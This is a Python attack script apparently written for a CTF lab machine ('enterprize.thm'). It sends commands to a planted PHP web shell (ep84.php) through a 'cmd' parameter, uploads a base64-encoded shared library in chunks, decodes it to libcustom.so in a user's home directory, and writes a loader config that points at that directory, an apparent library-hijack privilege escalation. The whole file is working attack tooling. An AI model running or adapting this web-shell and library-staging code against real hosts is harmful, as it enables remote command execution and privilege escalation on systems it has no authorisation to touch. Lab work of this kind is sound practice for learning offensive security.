#!/usr/bin/env python3
"""Stage a local library through the temporary CTF web shell."""

import argparse
import pathlib
import time

import requests


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("ip")
    parser.add_argument("base64_path", type=pathlib.Path)
    parser.add_argument("--shell-url", default="/fileadmin/_temp_/ep84.php")
    args = parser.parse_args()
    endpoint = f"http://{args.ip}{args.shell_url}"
    headers = {"Host": "maintest.enterprize.thm"}

    def command(cmd: str) -> str:
        for attempt in range(4):
            try:
                response = requests.get(
                    endpoint, params={"cmd": cmd}, headers=headers, timeout=8
                )
                response.raise_for_status()
                return response.text[:200]
            except requests.RequestException as exc:
                if attempt == 3:
                    raise RuntimeError(
                        f"Lab command failed after retries: {type(exc).__name__}; "
                        f"HTTP {response.status_code if 'response' in locals() else 'unknown'}; "
                        f"body={response.text[:120]!r}"
                    ) from None
                time.sleep(attempt + 1)
        raise AssertionError("unreachable")

    encoded = args.base64_path.read_text().strip()
    for offset in range(0, len(encoded), 800):
        part = encoded[offset : offset + 800]
        index = offset // 800
        command(f"printf %s '{part}' > /home/john/develop/ep-lib.part{index:03d}")
    command("cat /home/john/develop/ep-lib.part* > /home/john/develop/ep-lib.b64")
    print("Staged encoded bytes:", command("wc -c /home/john/develop/ep-lib.b64"))
    command(
        "base64 -d /home/john/develop/ep-lib.b64 > "
        "/home/john/develop/libcustom.so"
    )
    print("Library:", command("ls -l /home/john/develop/libcustom.so"))
    command("printf '/home/john/develop\\n' > /home/john/develop/test.conf")
    print("Loader config:", command("cat /home/john/develop/test.conf"))


if __name__ == "__main__":
    main()
